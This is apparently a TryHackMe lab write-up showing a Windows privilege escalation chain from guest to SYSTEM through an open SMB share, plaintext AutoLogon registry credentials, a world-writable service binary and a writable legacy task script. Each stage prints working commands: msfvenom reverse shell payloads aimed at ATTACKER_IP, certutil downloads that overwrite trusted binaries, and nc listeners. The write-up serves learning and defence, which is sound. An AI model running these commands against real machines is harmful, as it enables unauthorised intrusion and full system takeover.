# Windows Jump: From Guest Access to SYSTEM, Four Trust Assumptions at a Time

*A walkthrough of a TryHackMe Windows privilege escalation lab — a workstation left behind after layoffs, escalated from guest to SYSTEM.*

### Overview

Windows Jump simulates a standard workstation abandoned by IT after a round of layoffs — nothing alarming on the surface, but never properly decommissioned. The objective: escalate through the full chain.

```
guest → thmuser → notadmin → svcadmin → SYSTEM
```

Unlike a Linux box built around scheduled automation, this one is a tour of classic Windows-specific misconfigurations: an open SMB share, plaintext AutoLogon credentials in the registry, a world-writable service binary, and a legacy scheduled-task directory nobody remembered to lock down.

### Recon

```
nmap -sC 10.112.142.162
```

```
PORT     STATE SERVICE
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled but not required
```

SMB signing being "enabled but not required" is a known SMB relay attack indicator — worth noting, though it wasn't the path ultimately used here. RDP being open (3389) suggested the intended access method once credentials were found.

### Stage 1 — Guest → thmuser via an unauthenticated SMB share

Listing available shares with no credentials:

```
smbclient -L 10.112.142.162 -N
```

A `Public` share was listed. Connecting to it:

```
smbclient //10.112.142.162/Public -N
```

```
smb: \> get welcome.txt
```

`welcome.txt` contained the default credentials issued to new employees — `thmuser` and a password. With those, RDP access worked directly:

```
xfreerdp /v:TARGET_IP /u:thmuser /p:PASSWORD
```

First flag, found on the desktop: `C:\Users\thmuser\Desktop\flag1.txt` → `[REDACTED]`.

**Root cause:** an unauthenticated, world-readable SMB share contained onboarding documentation with live default credentials — a classic case of operational convenience (easy access for new hires) outliving the access control it should have had from day one.

### Stage 2 — thmuser → notadmin via AutoLogon credentials in the registry

A hint pointed toward a "winlogon credential pivot" — a reference to AutoAdminLogon, a legacy Windows feature where administrators configure a machine to automatically log into a specific account on every reboot. Windows stores those credentials in plaintext in the registry:

```
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

```
DefaultUserName: notadmin
DefaultPassword: P@ssw0rd!
```

With `AutoAdminLogon` set to `1`, this machine logs in as `notadmin` automatically on every boot — and any authenticated user can read the credential straight out of the registry. Switching to that account locally:

```
runas /user:notadmin cmd
```

Flag 2, on `notadmin`'s desktop → `[REDACTED]`.

**Root cause:** AutoAdminLogon stores its credentials in plaintext, in a registry key readable by any locally authenticated user by design. This feature should never be enabled on a machine with other local user accounts present — it effectively hands out the AutoLogon account's password to anyone who can log in at all.

### Stage 3 — notadmin → svcadmin via a world-writable service binary

With a shell as `notadmin`, the next step was enumerating services for ones running as a more privileged account with weak file permissions on their executable:

```
wmic service get name,pathname,startname | findstr /i "svcadmin"
```

```
THMSvc    C:\Windows\THMSVC\svc.exe    .\svcadmin
```

A service, `THMSvc`, ran as the local `svcadmin` account. Checking permissions on its binary:

```
icacls C:\Windows\THMSVC\svc.exe
```

```
Everyone:(F)
PRIVESC\notadmin:(I)(F)
BUILTIN\Administrators:(I)(F)
NT AUTHORITY\SYSTEM:(I)(F)
```

`Everyone:(F)` — full control, for any user, including `notadmin`. The binary could be overwritten freely. A reverse shell payload was generated:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe -o svc.exe
```

Getting the payload onto the target took a couple of failed attempts first: `wget` isn't a native Windows command, and pulling it over a UNC path (`copy \\ATTACKER_IP\svc.exe ...`) failed too, since UNC paths need an actual share name rather than a bare host, and no SMB share was running on the attacker side. Rather than stand up an SMB server, the payload was served over plain HTTP and pulled down with `certutil` — a built-in Windows binary with no setup required:

```
# attacker machine
python3 -m http.server 80
```

```
# target
certutil -urlcache -split -f http://ATTACKER_IP/svc.exe C:\Windows\THMSVC\svc.exe
```

This overwrote the original binary. With a listener running:

```
rlwrap nc -lvnp 4444
```

the service was restarted to trigger execution of the new binary:

```
sc stop THMSvc
sc start THMSvc
```

The service executed the payload under its configured account, returning a shell:

```
whoami
→ svcadmin
```

Flag 3 → `[REDACTED]`.

**Root cause:** an `Everyone:(F)` ACL on a binary executed by a privileged service. This is the same trust-boundary pattern seen in classic Linux privesc via writable cron scripts — a lower-privileged user can modify an artifact a higher-privileged process later executes without verification.

### Stage 4 — svcadmin → SYSTEM via a legacy scheduled-task directory

With a shell as `svcadmin`, the first check was current privileges:

```
whoami /priv
```

This returned only `SeChangeNotifyPrivilege`, `SeCreateGlobalPrivilege`, and a disabled `SeIncreaseWorkingSetPrivilege` — none of which enable token-based escalation techniques like the Potato family of exploits, which require `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`. That route was ruled out immediately.

Next, scheduled tasks running as SYSTEM:

```
schtasks /query /fo LIST /v | findstr /i "SYSTEM"
```

Nothing relevant came back. Rather than stop there, `C:\Windows\Tasks` was checked manually — a legacy directory from older Windows task-scheduling mechanisms that isn't necessarily tracked by the modern Task Scheduler service (which keeps its own registered tasks under `C:\Windows\System32\Tasks`). A file placed in the legacy folder can still be executed by something on the system without showing up in `schtasks` output.

```
dir C:\Windows\Tasks
```

```
cleanup.bat
```

```
type cleanup.bat
@echo off
del /Q /F "%TEMP%\*.tmp" 2>nul
```

A simple, unremarkable cleanup script — on its own, nothing. Permissions told a different story:

```
icacls C:\Windows\Tasks\cleanup.bat
```

```
BUILTIN\Users:(I)(RX)
PRIVESC\svcadmin:(I)(M)
BUILTIN\Administrators:(I)(F)
NT AUTHORITY\SYSTEM:(I)(F)
```

`svcadmin` had Modify rights — enough to overwrite the file's contents without owning it outright. SYSTEM having full control over the same file strongly implied something running as SYSTEM was what executed it. A second payload was generated:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=5555 -f exe -o shell.exe
```

Hosted and pulled the same way as before:

```
python3 -m http.server 8000
```

```
certutil -urlcache -split -f http://ATTACKER_IP:8000/shell.exe C:\Windows\Tasks\shell.exe
```

Then `cleanup.bat` was overwritten to call the payload instead of its original logic:

```
echo C:\Windows\Tasks\shell.exe > C:\Windows\Tasks\cleanup.bat
```

With a listener running:

```
rlwrap nc -lvnp 5555
```

Once whatever scheduled mechanism triggers `cleanup.bat` fired, the payload executed with SYSTEM privileges:

```
whoami
→ nt authority\system
```

Final flag, found in the root of C: → `[REDACTED]`. Full chain complete: `guest → thmuser → notadmin → svcadmin → SYSTEM`.

**Root cause:** a legacy, unmonitored task directory still being executed by a SYSTEM-level process, combined with Modify permissions granted to a non-privileged account on a file in that directory. The same trust-boundary failure as Stage 3 — a lower-privileged account could write to an artifact a higher-privileged process trusted and executed without verification — just surfacing in a different, easy-to-overlook corner of the filesystem.

### The full chain

| Stage | Technique | Category | Access gained |
|---|---|---|---|
| 1 | Unauthenticated SMB share with leaked default credentials | Information Disclosure | thmuser |
| 2 | Plaintext AutoLogon credentials in the registry | CWE-522 (Insufficiently Protected Credentials) | notadmin |
| 3 | World-writable service binary | CWE-732 (Incorrect Permission Assignment) | svcadmin |
| 4 | Writable file in a legacy SYSTEM-executed task directory | CWE-732 (Incorrect Permission Assignment) | SYSTEM |

### What I learned

- **"Nothing alarming on the surface" is exactly where leftover access lives.** Every credential and permission issue here was invisible from a high-level scan — each needed a specific, manual check (a registry key, an ACL, a legacy directory) to surface.
- **Legacy mechanisms don't disappear — they just stop being checked.** `C:\Windows\Tasks` isn't tracked by modern `schtasks` enumeration, but something on the system still executed files there. Don't assume a deprecated subsystem is inert just because the modern tooling doesn't show it.
- **`whoami /priv` first, every time.** Checking token privileges before chasing Potato-family exploits saved time chasing a path that was never viable on this box.
- **Windows file transfer has more friction than Linux, and that's worth planning for.** `wget` isn't native, and UNC paths need an actual share — `certutil -urlcache` pulling over plain HTTP is a reliable fallback that needs no additional setup on either end.
- **ACLs matter as much as the file's contents.** `cleanup.bat`'s own logic was harmless; its permissions were the entire vulnerability.

### Final takeaway

This box is a tidy illustration of what "IT never cleaned it up properly" actually looks like in practice: not one dramatic hole, but four small ones, each a leftover from a different kind of convenience — a documentation share for new hires, an AutoLogon setup for unattended boot, a service binary nobody locked down after deployment, and a legacy cleanup script from a system that's since moved on to modern task scheduling. None of these was added maliciously. All four, left in place together, added up to full SYSTEM compromise from a guest-level starting point.
